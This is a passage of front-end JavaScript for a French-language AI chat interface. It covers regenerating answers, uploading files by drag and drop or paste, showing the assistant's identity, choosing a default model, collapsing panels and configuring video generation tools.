        const body    = msgDiv.querySelector('.msg-body');
        const oldContent = msgDiv.querySelector('.msg-content');
        const actions    = msgDiv.querySelector('.msg-actions');
        // Place d'origine du contenu : un refus AVANT toute suppression côté
        // serveur (régénération d'image impossible) le remet exactement là.
        const oldContentNext = oldContent ? oldContent.nextSibling : null;
        if (oldContent) oldContent.remove();
        if (actions)    actions.remove();
        // La suggestion de suite visait la réponse remplacée.
        delete msgDiv.dataset.suggestion;
        window.MiaComposerHints?.setSuggestion?.(null);

        const newContent = document.createElement('div');
        newContent.className = 'msg-content streaming';
        newContent.dataset.raw = '';
        newContent.innerHTML = '<span class="md-render"></span>';
        newContent.insertBefore(buildStreamPhaseEl('analyzing'), newContent.firstChild);
        body.appendChild(newContent);

        // Boutons rendus à la réponse quand rien n'a pu être lancé.
        const restoreActions = () => {
            if (body.querySelector('.msg-actions')) return;
            const el = document.createElement('div');
            el.className = 'msg-actions';
            el.innerHTML = buildAssistantActionsHtml(newContent.dataset?.raw || '');
            body.appendChild(el);
        };

        // Mêmes options qu'un envoi : la demande est rejouée par le MÊME tour
        // côté serveur (outils, connecteurs cochés, recherche Internet).
        const fd = new FormData();
        fd.append('llm', llmSelect?.value || 'openai');
        appendTurnOptions(fd);
        // Régénération d'une image : l'outil image engagé départage, côté
        // serveur, deux outils du moteur qui a produit l'image.
        if (selectedTool?.type === 'image') fd.append('tool_id', String(selectedTool.id));

        let response;
        try {
            response = await fetchWithSessionGuard(`/chat/${cid}/regenerate`, { method: 'POST', headers: { 'X-CSRF-Token': csrfToken }, body: fd });
        } catch (err) {
            if (err instanceof Error && err.message === 'SESSION_EXPIRED') return;
            renderInlineError(newContent, {
                kind: 'network',
                title: t('Connexion impossible'),
                message: t('Impossible de contacter le serveur. Vérifiez votre connexion puis réessayez.'),
            });
            restoreActions();
            return;
        }
        const payload = await response.json().catch(() => ({}));

        if (response.status === 429 && handleQuotaExceededPayload(payload)) {
            newContent.__streamRenderFinalized = true;
            const md = newContent.querySelector('.md-render');
            if (md) md.textContent = t('Quota crédits mensuel atteint.');
            newContent.classList.remove('streaming');
            newContent.querySelector('.stream-phase')?.remove();
            return;
        }
        if (payload.kept || (!response.ok && response.status < 500)) {
            // Refus AVANT toute suppression côté serveur (outil d'origine
            // retiré, modèle non autorisé, conversation de workflow, demande
            // introuvable) : la réponse est intacte, on la remet.
            newContent.remove();
            if (oldContent) body.insertBefore(oldContent, oldContentNext && oldContentNext.parentNode === body ? oldContentNext : null);
            if (actions) body.appendChild(actions);
            showToast(payload.error || (payload.kept ? t('Impossible de regénérer cette image.') : t('La génération n\'a pas pu être lancée. Réessayez.')), 'error');
            return;
        }
        if (!response.ok || !payload.job_id) {
            renderInlineError(newContent, {
                kind: response.status >= 500 ? 'server' : 'bad_request',
                title: response.status >= 500 ? t('Erreur du serveur') : t('Demande refusée par le serveur'),
                message: payload.error || t('La génération n\'a pas pu être lancée. Réessayez.'),
            });
            restoreActions();
            return;
        }

        // Badge et crédits de l'ancienne réponse : ils ne valent plus.
        body.querySelector('.msg-llm-badge')?.remove();

        if (payload.type === 'chat') {
            // Tour de chat rejoué : ce qui accompagnait la réponse remplacée
            // (actions menées, plan, note d'avancement, cartes — closes côté
            // serveur —, mémoire, tables) cède la place à ce que le nouveau
            // tour affichera en direct.
            body.querySelectorAll(':scope > .msg-trace, :scope > .msg-plan, :scope > .msg-progress, :scope > .drive-confirm-card, :scope > .memory-chip, :scope > .msg-tables')
                .forEach(el => el.remove());
            delete msgDiv.dataset.suite;
            delete msgDiv.dataset.polishOffer;
            syncDriveBatchBar();
            syncContinueButton();
            // Réservée sous la réponse, invisible pendant l'écriture (main.css).
            const jobActions = document.createElement('div');
            jobActions.className = 'msg-actions';
            jobActions.innerHTML = buildAssistantActionsHtml('');
            body.appendChild(jobActions);
            attachChatJob(payload.job_id, cid, newContent);
            return;
        }

        // Réponse de l'outil image : le serveur relance une IMAGE (job
        // `image`, même outil, même demande).
        newContent.querySelector('.stream-phase')?.remove();
        // Conteneur des actions, rempli à la fin du job
        // (JOB_TYPES.image → refreshAssistantActions).
        const jobActions = document.createElement('div');
        jobActions.className = 'msg-actions';
        body.appendChild(jobActions);
        attachJob(payload.job_id, { type: 'image', convId: String(cid), el: newContent, data: payload });
        setJobStatus(newContent, jobStatusLabel({ type: 'image', data: {} }));
    }
});

// ---- Fichiers : drag & drop, sélection, upload ----
const MAX_FILES = 10;

function handleFilesAdded(newFiles) {
    const remaining = MAX_FILES - pendingFiles.length;
    if (remaining <= 0) {
        showToast(t('Maximum {max} fichiers par message.', { max: MAX_FILES }), 'error');
        fileInput.value = '';
        return;
    }
    const list = Array.from(newFiles);
    if (list.length > remaining) {
        showToast(t('Maximum {max} fichiers par message — seuls les {n} premiers ont été ajoutés.', { max: MAX_FILES, n: remaining }), 'error');
    }
    list.slice(0, remaining).forEach(file => uploadFile(file));
    fileInput.value = '';
}

// Fichier trop lourd pour sa nature : refusé AVANT l'envoi (inutile de faire
// monter 80 Mo pour se l'entendre dire), avec l'explication du serveur
// (window.FILE_UPLOAD_LIMITS ← FileExtractor::clientUploadLimits). La nature
// se devine ici par l'extension ; le serveur, qui lit le contenu, reste juge.
function fileTooLargeMessage(file, cfg) {
    if (!cfg || !cfg.limits || !file) return null;
    const ext = String(file.name || '').toLowerCase().split('.').pop();
    const kind = ext === 'pdf' ? 'pdf' : (ext === 'pptx' ? 'pptx' : 'other');
    const max = cfg.limits[kind];
    if (!max || !(file.size > max)) return null;
    const size = (file.size / (1024 * 1024)).toFixed(1).replace('.', cfg.decimal || ',') + ' ' + (cfg.unit || 'Mo');
    const head = String(cfg.head || '').split('{nom}').join(file.name).split('{taille}').join(size);
    return head + ' ' + String((cfg.rules || {})[kind] || '');
}

async function uploadFile(file) {
    const tooLarge = fileTooLargeMessage(file, window.FILE_UPLOAD_LIMITS);
    if (tooLarge) {
        alert(tooLarge);
        return;
    }
    const chip = createChip(file.name, file.type);

    // Fige le contenu en mémoire AVANT tout await réseau. Une File issue d'un
    // glisser-déposer est adossée à un jeton lié au drag que Chromium invalide
    // dès qu'on rend la main à la boucle d'événements (ex. création de
    // conversation sur l'accueil) → l'upload échouait (net::ERR_UPLOAD_FILE_CHANGED),
    // affiché à tort comme un souci de taille. Les fichiers du trombone (input)
    // ne sont pas concernés, mais recopier quelques Mo est indolore et fiabilise
    // les deux chemins. Repli sur la File d'origine si la lecture échoue.
    let toSend = file;
    try {
        const buf = await file.arrayBuffer();
        toSend = new File([buf], file.name, { type: file.type || 'application/octet-stream' });
    } catch (_) { /* File illisible : on tente quand même l'envoi d'origine */ }

    let cid = convId();
    if (!cid) {
        if (!await createConversation()) {
            chip.remove();
            if (!fileChips.querySelector('.file-chip')) fileChips.style.display = 'none';
            return;
        }
        cid = convId();
    }

    const fd = new FormData();
    fd.append('file', toSend);

    let data;
    try {
        const res = await fetch(`/chat/${cid}/upload`, { method: 'POST', headers: { 'X-CSRF-Token': csrfToken }, body: fd });
        data = await res.json();
    } catch (e) {
        chip.remove();
        if (!fileChips.querySelector('.file-chip')) fileChips.style.display = 'none';
        alert(t('Échec de l\'envoi du fichier « ') + file.name + t(' ». Réessayez.'));
        return;
    }

    if (data.error) {
        chip.remove();
        if (!fileChips.querySelector('.file-chip')) fileChips.style.display = 'none';
        alert(data.error);
        return;
    }

    const previewUrl = toSend.type.startsWith('image/') ? URL.createObjectURL(toSend) : null;
    chip.dataset.token = data.token;
    chip.querySelector('.chip-spinner')?.remove();
    if (previewUrl) {
        const thumb = chip.querySelector('.chip-thumb');
        if (thumb) { thumb.src = previewUrl; thumb.style.display = ''; }
    }

    pendingFiles.push({ token: data.token, name: data.name, type: data.type, previewUrl });
    sendBtn.disabled = false;
}

function createChip(name, type) {
    fileChips.style.display = '';

    const chip = document.createElement('div');
    chip.className = 'file-chip';

    const isImage = type.startsWith('image/');
    chip.innerHTML = `
        ${isImage ? `<img class="chip-thumb" src="" alt="" style="display:none">` : `<svg class="chip-icon" width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M14 2H6a2 2 0 0 0-2 2v16a2 2 0 0 0 2 2h12a2 2 0 0 0 2-2V8z"/></svg>`}
        <span class="chip-name">${escHtml(name)}</span>
        <span class="chip-spinner"></span>
        <button type="button" class="chip-remove" title="Retirer">×</button>`;

    chip.querySelector('.chip-remove').addEventListener('click', () => {
        const token = chip.dataset.token;
        if (token) pendingFiles = pendingFiles.filter(f => f.token !== token);
        chip.remove();
        if (!fileChips.querySelector('.file-chip')) fileChips.style.display = 'none';
        if (msgInput.value.trim() === '' && pendingFiles.length === 0) sendBtn.disabled = true;
    });

    fileChips.appendChild(chip);
    return chip;
}

function clearFiles() {
    pendingFiles = [];
    fileChips.innerHTML = '';
    fileChips.style.display = 'none';
    showFilesHint('');
}

/** Remet en place des fichiers déjà envoyés : le message n'a pas pu partir. */
function restoreFiles(files) {
    files.forEach((file) => {
        const chip = createChip(file.name, file.type || '');
        chip.dataset.token = file.token;
        chip.querySelector('.chip-spinner')?.remove();
        const thumb = chip.querySelector('.chip-thumb');
        if (thumb && file.previewUrl) { thumb.src = file.previewUrl; thumb.style.display = ''; }
        pendingFiles.push(file);
    });
}

function showFilesHint(msg) {
    const hint = document.getElementById('llmFileHint');
    if (!hint) return;
    if (msg) { hint.textContent = msg; hint.style.display = ''; }
    else { hint.style.display = 'none'; hint.textContent = ''; }
}

// Sélection via le menu « + » (fichiers/photos et prise de photo mobile)
fileInput?.addEventListener('change', () => handleFilesAdded(fileInput.files));
document.getElementById('cameraInput')?.addEventListener('change', e => handleFilesAdded(e.target.files));

// Drag & drop sur la zone de saisie
(function () {
    if (!inputBox) return;
    let dragCounter = 0;

    inputBox.addEventListener('dragenter', e => {
        e.preventDefault();
        dragCounter++;
        inputBox.classList.add('drag-over');
    });

    inputBox.addEventListener('dragleave', () => {
        dragCounter--;
        if (dragCounter <= 0) { dragCounter = 0; inputBox.classList.remove('drag-over'); }
    });

    inputBox.addEventListener('dragover', e => e.preventDefault());

    inputBox.addEventListener('drop', e => {
        e.preventDefault();
        dragCounter = 0;
        inputBox.classList.remove('drag-over');
        if (e.dataTransfer.files.length > 0) handleFilesAdded(e.dataTransfer.files);
    });
})();

// Coller (Ctrl/Cmd+V) une image ou un document depuis le presse-papier dans la zone de saisie
msgInput?.addEventListener('paste', e => {
    const items = e.clipboardData?.items;
    if (!items || items.length === 0) return;

    // Extensions → MIME pour compléter quand le presse-papier omet le type
    const EXT_MIME = {
        pdf:  'application/pdf',
        txt:  'text/plain',
        md:   'text/plain',
        docx: 'application/vnd.openxmlformats-officedocument.wordprocessingml.document',
        xlsx: 'application/vnd.openxmlformats-officedocument.spreadsheetml.sheet',
    };
    const ALLOWED_DOC_MIMES = new Set(Object.values(EXT_MIME));

    const pastedFiles = [];
    for (const item of items) {
        if (item.kind !== 'file') continue;
        const blob = item.getAsFile();
        if (!blob) continue;

        if (item.type.startsWith('image/')) {
            // Image : comportement existant — donne un nom exploitable
            const ext  = (blob.type.split('/')[1] || 'png').split('+')[0];
            const name = blob.name && blob.name !== 'image.png'
                ? blob.name
                : 'collage-' + Date.now() + '.' + ext;
            pastedFiles.push(new File([blob], name, { type: blob.type }));
        } else {
            // Document — le type peut être vide sur certains navigateurs/OS
            let mime = item.type;
            const rawName = blob.name || '';
            if (!mime && rawName) {
                const ext = rawName.split('.').pop().toLowerCase();
                mime = EXT_MIME[ext] || '';
            }
            if (mime && ALLOWED_DOC_MIMES.has(mime)) {
                const name = rawName || ('document-' + Date.now());
                pastedFiles.push(new File([blob], name, { type: mime }));
            }
        }
    }

    if (pastedFiles.length > 0) {
        e.preventDefault();
        handleFilesAdded(pastedFiles);
    }
});

// ---- Suppression de conversation ----
// ---- Suppression de conversation (délégation — fonctionne aussi pour les convs créées dynamiquement) ----
// ---- Nouvelle conversation → page d'accueil (choix LLM / assistant), sans popup ----
// [data-new-chat] : bouton de la sidebar ET bouton « + » du header mobile.
document.querySelectorAll('[data-new-chat]').forEach(btn => {
    btn.addEventListener('click', async () => {
        if (!await ensureSessionActive()) return;
        window.location.href = '/';
    });
});

// La modale « Nouveautés » (bouton de version du pied de page) vit dans
// public/assets/js/whats-new.js — partagée avec la page À propos.

// ---- Couleur d'assistant ----
// La couleur ne teinte plus l'écran (dégradé de fond, cadre, bandeau) : elle est
// posée en variable CSS sur .chat-main et le CSS la porte sur la pilule de saisie
// et sur l'identité de l'assistant (.has-assistant, --composer-accent). Le
// serveur pose la même variable au rendu : pas de flash au chargement.
function applyProfileColor(color) {
    const main = document.querySelector('.chat-main');
    if (!main) return;
    const hex = String(color || '').trim();
    if (/^#[0-9a-fA-F]{6}$/.test(hex)) main.style.setProperty('--profile-accent', hex);
    else main.style.removeProperty('--profile-accent');
}

/**
 * Identité de l'assistant dans le composer (rangée haute de la pilule).
 * SOURCE UNIQUE du remplissage au changement de conversation : nom, avatar,
 * description, modèle + version, outils, bases, bouton Modifier, et la classe
 * .has-assistant qui masque la toolbar et colore la pilule. Les détails sont
 * toujours REPLIÉS à l'arrivée sur une conversation (défaut demandé : gagner de
 * la place ; le chevron les déploie). `profile === null` = pas d'assistant.
 *
 * Note de synchronisation : le rendu initial est celui du gabarit
 * (templates/chat/index.php, #assistantIdentity) — mêmes ids, même structure.
 */
function renderAssistantIdentity(profile, ctx = {}) {
    const main    = document.querySelector('.chat-main');
    const root    = document.getElementById('assistantIdentity');
    const editBtn = document.getElementById('profileEditBtn');
    main?.classList.toggle('has-assistant', !!profile);
    if (!root) return;
    if (!profile) {
        root.hidden = true;
        if (editBtn) editBtn.hidden = true;
        return;
    }
    const $ = id => document.getElementById(id);
    const avatarFile = String(profile.avatar || '').split('/').pop();
    const avatarSrc  = avatarFile ? '/assets/img/profils/' + avatarFile : (window.LOGO_URL || '/assets/img/logo.png');
    if ($('assistantIdentityAvatar')) $('assistantIdentityAvatar').src = avatarSrc;
    if ($('assistantIdentityName'))   $('assistantIdentityName').textContent = profile.name || t('Assistant');
    if ($('assistantIdentityDesc'))   $('assistantIdentityDesc').textContent =
        profile.description || t('Cet assistant applique des instructions dédiées à ce cas d\'usage.');

    const llmKey  = String(ctx.llmKey || '');
    const llmInfo = ctx.llmInfo || {};
    if ($('assistantIdentityLlmIcon'))     $('assistantIdentityLlmIcon').src = llmInfo.logo || (window.LOGO_URL || '');
    if ($('assistantIdentityLlmProvider')) $('assistantIdentityLlmProvider').textContent =
        llmInfo.provider || (llmKey.split('::')[0] || llmKey);
    if ($('assistantIdentityLlmVersion'))  $('assistantIdentityLlmVersion').textContent =
        llmInfo.version || llmInfo.label || (llmKey.split('::')[1] || llmKey);

    const toolsEl = $('assistantIdentityTools');
    if (toolsEl) {
        const icons = window.TOOL_TYPE_ICONS || {};
        toolsEl.innerHTML = (ctx.tools || []).map(outil => {
            const icon = icons[outil.type] || icons.generic || '';
            return `<span class="assistant-identity-chip" title="Outil de cet assistant — appelé automatiquement par le modèle">${icon}<span>${escHtml(outil.name || '')}</span></span>`;
        }).join('');
    }
    const kbsEl = $('assistantIdentityKbs');
    if (kbsEl) {
        const kbs = ctx.kbs || [];
        kbsEl.hidden = kbs.length === 0;
        kbsEl.title  = kbs.map(k => k.name || '').filter(Boolean).join(', ');
        const label = $('assistantIdentityKbsLabel');
        if (label) label.textContent = tn(kbs.length, '{n} base de connaissances', '{n} bases de connaissances');
    }

    // Horloge : programmer une tâche avec CET assistant (lien sans JavaScript
    // mis à jour au changement de conversation, comme celui de « Modifier »).
    const scheduleBtn = document.getElementById('assistantScheduleBtn');
    if (scheduleBtn) {
        scheduleBtn.dataset.profileId = String(profile.id);
        scheduleBtn.href = '/settings/schedules/new?compose=1&profile=' + encodeURIComponent(String(profile.id));
    }

    // Raccourci d'édition : le droit est tranché côté serveur, assistant par
    // assistant (un creator ne gère que les siens).
    if (editBtn) {
        editBtn.hidden = !ctx.canManage;
        editBtn.href   = '/admin/profiles/' + encodeURIComponent(String(profile.id)) + '/edit';
    }

    const details = $('assistantIdentityDetails');
    const toggle  = $('assistantIdentityToggle');
    if (details) details.hidden = true;
    toggle?.setAttribute('aria-expanded', 'false');
    root.hidden = false;
}

/** Présentation d'un assistant dans une conversation encore vide (même DOM que le gabarit). */
function buildAssistantWelcomeHtml(profile) {
    const avatarFile = String(profile.avatar || '').split('/').pop();
    const avatarSrc  = avatarFile ? '/assets/img/profils/' + avatarFile : (window.LOGO_URL || '/assets/img/logo.png');
    const desc = profile.description
        ? `<p class="assistant-welcome-desc">${escHtml(profile.description)}</p>` : '';
    return `<div class="chat-welcome assistant-welcome" id="assistantWelcome">
        <img class="assistant-welcome-avatar" src="${escAttr(avatarSrc)}" alt="">
        <p class="assistant-welcome-kicker">Assistant</p>
        <h2 class="assistant-welcome-name">${escHtml(profile.name || 'Assistant')}</h2>
        ${desc}
    </div>`;
}

// Repli / déploiement des caractéristiques de l'assistant (chevron de la pilule).
(function () {
    const toggle  = document.getElementById('assistantIdentityToggle');
    const details = document.getElementById('assistantIdentityDetails');
    if (!toggle || !details) return;
    toggle.addEventListener('click', () => {
        const open = details.hidden;
        details.hidden = !open;
        toggle.setAttribute('aria-expanded', open ? 'true' : 'false');
    });
})();

// Appliquer la couleur de l'assistant actuel au chargement
(function () {
    const sel = document.getElementById('profileSelect');
    if (!sel) return;
    const opt = sel.options[sel.selectedIndex];
    if (opt) applyProfileColor(opt.dataset.color || '');
})();

profileSel?.addEventListener('change', () => {
    const opt = profileSel.options[profileSel.selectedIndex];
    applyProfileColor(opt?.dataset.color || '');
});

// ---- LLM Picker ----
/**
 * Un seul popover ouvert à la fois dans le composer (« + », bases, assistants,
 * modèle). SOURCE UNIQUE : quatre gestionnaires qui se ferment mutuellement à
 * la main, c'est douze lignes à tenir à jour au cinquième popover — et une
 * oubliée ne se voit pas.
 * @param {string} except  clé du popover à NE PAS fermer
 */
window.closeComposerPopovers = function (except) {
    if (except !== 'plus') window.closePlusMenu?.();
    if (except !== 'kb')   window.closeKbPicker?.();
    if (except !== 'assistant') {
        document.getElementById('assistantPickerList')?.style.setProperty('display', 'none');
        document.getElementById('assistantPickerBtn')?.setAttribute('aria-expanded', 'false');
    }
    if (except !== 'llm') document.getElementById('llmPickerList')?.style.setProperty('display', 'none');
};

/**
 * Téléphone : place disponible AU-DESSUS de la pilule pour un popover du
 * composer (« + », assistants, bases), que main.css (bloc ≤ 768 px) pose juste
 * au-dessus d'elle. Sans elle, le panneau garde le plafond de la feuille de
 * style et sortirait par le haut quand la pilule est centrée (accueil) ou
 * haute (long texte, pièces jointes). Relue à l'ouverture et quand la zone
 * visible change (clavier qui se ferme, barre d'adresse).
 * @param {HTMLElement|null} panel
 */
window.fitComposerPopover = function (panel) {
    if (!panel) return;
    if (!window.matchMedia('(max-width: 768px)').matches) {
        panel.style.removeProperty('--composer-popover-room');
        return;
    }
    const box = document.getElementById('inputBox');
    if (!box) return;
    const header = document.getElementById('mobileHeader')?.getBoundingClientRect();
    const plafond = header && header.height > 0 ? Math.max(0, header.bottom) : 0;
    // Pixels d'ÉCRAN (getBoundingClientRect) → pixels de page : la taille
    // d'affichage zoomerait une seconde fois la hauteur écrite.
    const z = window.miaUiZoom ? window.miaUiZoom() : 1;
    const place = (box.getBoundingClientRect().top - plafond - 16) / z;
    panel.style.setProperty('--composer-popover-room', Math.max(160, Math.floor(place)) + 'px');
};
(function () {
    const refit = () => ['plusMenuPanel', 'assistantPickerList', 'kbPickerPanel', 'llmPickerList']
        .forEach(id => window.fitComposerPopover(document.getElementById(id)));
    window.visualViewport?.addEventListener('resize', refit);
    window.addEventListener('resize', refit);
})();

(function () {
    const btn  = document.getElementById('llmPickerBtn');
    const list = document.getElementById('llmPickerList');
    const inp  = document.getElementById('llmSelect');
    if (!btn || !list) return;

    btn.addEventListener('click', e => {
        e.stopPropagation();
        window.closeComposerPopovers('llm');
        const willOpen = list.style.display === 'none';
        list.style.display = willOpen ? '' : 'none';
        // Téléphone : la liste est posée au-dessus de la pilule (main.css),
        // sa hauteur suit la place qui y reste.
        if (willOpen) window.fitComposerPopover(list);
    });

    // Applique un modèle au chat (champ caché + chip + barres d'info).
    // Extrait du handler de clic : la modale « changer de modèle » des
    // connecteurs applique exactement la même bascule.
    const applyItem = (item, keepOpen = false) => {
        const val   = item.dataset.value;
        const logo  = item.dataset.logo;
        const label = item.dataset.label;
        inp.value = val;
        btn.querySelector('img').src = logo;
        btn.querySelector('span').textContent = label;
        list.querySelectorAll('.llm-picker-item').forEach(i => i.classList.remove('active'));
        item.classList.add('active');
        if (!keepOpen) list.style.display = 'none';
        updateLlmInfoBar(val);
        updateTopToolbarMeta({ modelLabel: label, modelCost: item.dataset.cost || 0, modelCostTitle: item.dataset.costTitle || '', modelLogo: item.dataset.logo || '' });
        updateImageToggle(val);
    };

    // Bascule programmatique vers un modèle du picker. Renvoie false si le
    // slug n'est pas dans la liste autorisée pour cet utilisateur.
    window.applyLlmChoice = (value) => {
        const item = Array.from(list.querySelectorAll('.llm-picker-item[data-value]'))
            .find(i => i.dataset.value === value);
        if (!item) return false;
        applyItem(item);
        return true;
    };

    list.querySelectorAll('.llm-picker-item:not(.modal-llm-item)').forEach(item => {
        item.addEventListener('click', () => applyItem(item));
    });

    // Étoile « modèle par défaut » (LlmPreference, POST /settings/llm-default) :
    // un geste, enregistré aussitôt sur le compte. Toucher l'étoile d'un modèle
    // en fait le sien ; toucher celle du sien revient au modèle de
    // l'organisation. Elle ne change PAS le modèle de la conversation affichée
    // — sauf sur une page d'accueil encore vide : sa conversation est
    // justement la prochaine nouvelle. Textes traduits par le serveur
    // (window.LLM_PREFERENCE.texts), {model} remplacé ici.
    const pref = window.LLM_PREFERENCE || null;
    const itemFor = (value) => Array.from(list.querySelectorAll('.llm-picker-item[data-value]'))
        .find(i => i.dataset.value === value) || null;
    const prefText = (key, label) => String(pref?.texts?.[key] || '').replace('{model}', label);
    const paintStars = (state) => {
        if (!pref || !state) return;
        pref.mine      = state.mine || '';
        pref.effective = state.effective || '';
        list.querySelectorAll('.llm-picker-item[data-value]').forEach(item => {
            const value     = item.dataset.value;
            const isMine    = pref.mine !== '' && value === pref.mine;
            const isDefault = value === pref.effective;
            item.classList.toggle('is-mine', isMine);
            item.classList.toggle('is-default', isDefault);
            const star = item.querySelector('[data-llm-fav]');
            if (!star) return;
            const text = prefText(isMine ? 'mine' : (isDefault ? 'org' : 'set'), item.dataset.label || value);
            star.title = text;
            star.setAttribute('aria-label', text);
            star.setAttribute('aria-pressed', isMine ? 'true' : 'false');
        });
    };
    const onStar = async (e) => {
        // Avant le clic de la ligne (qui choisirait le modèle) et la fermeture
        // de la liste par le document.
        e.preventDefault();
        e.stopPropagation();
        const star = e.currentTarget;
        const item = star.closest('.llm-picker-item');
        if (!pref || !item || star.disabled) return;
        const value  = item.dataset.value;
        const wanted = value === pref.mine ? '' : value;
        const before = pref.effective;
        star.disabled = true;
        try {
            const fd = new FormData();
            fd.append('llm', wanted);
            const res  = await fetchWithSessionGuard('/settings/llm-default', {
                method: 'POST',
                headers: { 'X-CSRF-Token': csrfToken, 'Accept': 'application/json' },
                body: fd,
            });
            const data = await res.json().catch(() => null);
            if (!res.ok || !data?.ok) throw new Error(data?.error || '');
            paintStars(data.state);
            const effective = itemFor(pref.effective);
            const label     = effective?.dataset.label || data.label || pref.effective;
            showToast(prefText(wanted === '' ? 'reset' : 'saved', label), 'success');
            // Page d'accueil encore vide : le nouveau défaut s'applique à SA
            // conversation, sauf si la personne y a déjà choisi un autre modèle.
            const onEmptyHome = !document.getElementById('convId')?.value
                && !document.querySelector('#chatMessages .message');
            if (onEmptyHome && effective && inp.value === before) applyItem(effective, true);
        } catch (err) {
            if (err instanceof Error && err.message === 'SESSION_EXPIRED') return;
            showToast((err instanceof Error && err.message) || prefText('error', ''), 'error');
        } finally {
            star.disabled = false;
        }
    };
    list.querySelectorAll('[data-llm-fav]').forEach(star => star.addEventListener('click', onStar));

    document.addEventListener('click', () => { list.style.display = 'none'; });

    // Initialisation de la barre d'info et du toggle image
    updateLlmInfoBar(inp?.value);
    updateImageToggle(inp?.value);
})();

// ---- Repli/déploiement du bandeau d'infos (toolbar) ----
(function() {
    const toolbar = document.getElementById('chatToolbar');
    const btn     = document.getElementById('toolbarCollapseBtn');
    if (!toolbar || !btn) return;
    const KEY = 'toolbarCollapsed';

    function apply(collapsed) {
        toolbar.classList.toggle('is-collapsed', collapsed);
        btn.setAttribute('aria-expanded', collapsed ? 'false' : 'true');
        btn.setAttribute('aria-label', collapsed ? t('Afficher le bandeau') : t('Masquer le bandeau'));
    }

    // Replié par défaut : seul un « 0 » mémorisé (la personne l'a déplié)
    // le rouvre. Stockage indisponible (navigation privée) : replié.
    let stored = null;
    try { stored = localStorage.getItem(KEY); } catch (_e) {}
    apply(stored !== '0');

    btn.addEventListener('click', () => {
        const collapsed = !toolbar.classList.contains('is-collapsed');
        apply(collapsed);
        try { localStorage.setItem(KEY, collapsed ? '1' : '0'); } catch (_e) {}
    });
})();

// ---- Repli/déploiement du volet latéral (desktop) ----
(function() {
    const sidebar     = document.getElementById('sidebar');
    const collapseBtn = document.getElementById('sidebarCollapseBtn');
    const reopenBtn   = document.getElementById('sidebarReopenBtn');
    if (!sidebar || !collapseBtn) return;
    const KEY = 'sidebarCollapsed';

    function apply(collapsed) {
        document.body.classList.toggle('sidebar-collapsed', collapsed);
        collapseBtn.setAttribute('aria-expanded', collapsed ? 'false' : 'true');
        reopenBtn?.setAttribute('aria-expanded', collapsed ? 'false' : 'true');
    }

    apply(localStorage.getItem(KEY) === '1');

    function setCollapsed(collapsed) {
        apply(collapsed);
        localStorage.setItem(KEY, collapsed ? '1' : '0');
    }

    collapseBtn.addEventListener('click', () => {
        // Mobile : le volet est un drawer (nav-drawer.js), le bouton le referme.
        if (window.innerWidth <= 768) {
            window.NavDrawer?.close();
            return;
        }
        setCollapsed(true);
    });
    reopenBtn?.addEventListener('click', () => setCollapsed(false));

    // Exposé pour les autres scripts (déployer ou replier le volet sans
    // connaître son balisage).
    window.MiaSidebar = {
        expand:   () => setCollapsed(false),
        collapse: () => setCollapsed(true),
    };
})();

// ---- Fermeture du drawer mobile à la navigation ----
// L'ouverture/fermeture du drawer est portée par nav-drawer.js ([data-drawer-toggle]).
// Ici : sur mobile, la sidebar se ferme uniquement sur navigation vers une conv
// (pas sur clic du menu 3-points ni de l'input de renommage).
(function() {
    function closeOnConvClick(e) {
        if (window.innerWidth > 768) return;
        if (e.target.closest('[data-conv-menu]')) return;
        if (e.target.closest('#convMenu')) return;
        if (e.target.closest('.conv-title-edit')) return;
        const it = e.target.closest('.conv-item');
        if (it && !it.classList.contains('is-editing')) window.NavDrawer?.close();
    }
    document.getElementById('convList')?.addEventListener('click', closeOnConvClick);
})();

// ---- Rendu markdown des messages existants ----
document.querySelectorAll('.msg-content[data-role="assistant"]').forEach(el => {
    const raw = el.dataset.raw || '';
    const mdEl = el.querySelector('.md-render');
    if (mdEl && raw && looksLikeErrorMessage(raw)) {
        // Erreur persistée : même bloc qu'en direct et qu'au changement de
        // conversation. Ce chemin — le chargement complet de la page — rendait
        // le texte ⚠ en simple Markdown, sans titre ni encadré.
        mdEl.innerHTML = buildErrorBlockHtml(errorPayloadFromText(raw));
        el.dataset.errorBlock = '1';
    } else if (mdEl && raw) {
        mdEl.innerHTML = renderAssistantMarkdown(raw, webOfContent(el));
        hydrateGeneratedFiles(mdEl);
        initCodeCopyBtns(el);
        renderMermaidBlocks(el);
    }
    // Boutons d'action pour les messages PHP rendus
    const body = el.closest('.msg-body');
    if (body && !body.querySelector('.msg-actions')) {
        const actions = document.createElement('div');
        actions.className = 'msg-actions';
        actions.innerHTML = buildAssistantActionsHtml(raw);
        body.appendChild(actions);
    }
});

// ---- Scroll initial en bas ----
scrollBottom(true);

function escHtml(str) {
    return str.replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;');
}

// ---- Outil de génération actif ----
// État unique de l'outil engagé, posé par applySelectedTool() (menu « + ») et
// mémorisé par conversation — cf. la section « Mémoire de l'outil actif ».
let selectedTool = null; // {id, type, name, provider, model} ou null
// Lecture seule pour tool-suggest.js : un outil engagé désactive la suggestion.
window.__getSelectedTool = () => selectedTool;
const videoToolsMap = new Map((window.VIDEO_TOOLS || []).map(tool => [String(tool.id), tool]));
const htmlToolsMap  = new Map((window.HTML_TOOLS  || []).map(tool => [String(tool.id), tool]));
const videoToolCapabilities = window.VIDEO_TOOL_CAPABILITIES || {};
let videoConfigModalBound = false;
let activeVideoConfigResolve = null;

function escAttr(str) {
    return escHtml(String(str || '')).replace(/"/g, '&quot;');
}

function defaultVideoCapabilitiesForTool(tool) {
    const provider = tool?.provider || 'openai';
    const model = tool?.model || 'sora-2';
    if (provider === 'openai') {
        return {
            provider,
            provider_label: 'OpenAI (Sora)',
            model_options: [
                { value: 'sora-2', label: 'Sora 2' },
            ],
            seconds_options: [
                { value: '4', label: '4 secondes' },
                { value: '8', label: '8 secondes' },
                { value: '12', label: '12 secondes' },
            ],
            size_options: [
                { value: '720x1280', label: '720×1280 (portrait)' },
                { value: '1280x720', label: '1280×720 (paysage)' },
                { value: '1024x1792', label: t('1024×1792 (portrait HD)') },
                { value: '1792x1024', label: t('1792×1024 (paysage HD)') },
            ],
            format_options: [
                { value: 'mp4', label: 'MP4' },
            ],
            defaults: {
                model,
                seconds: '4',
                size: '720x1280',
                format: 'mp4',
            },
        };
    }

    return {
        provider,
        provider_label: provider || 'Provider',
        model_options: [{ value: model, label: model }],
        seconds_options: [{ value: '4', label: '4 secondes' }],
        size_options: [{ value: '720x1280', label: '720x1280' }],
        format_options: [{ value: 'mp4', label: 'MP4' }],
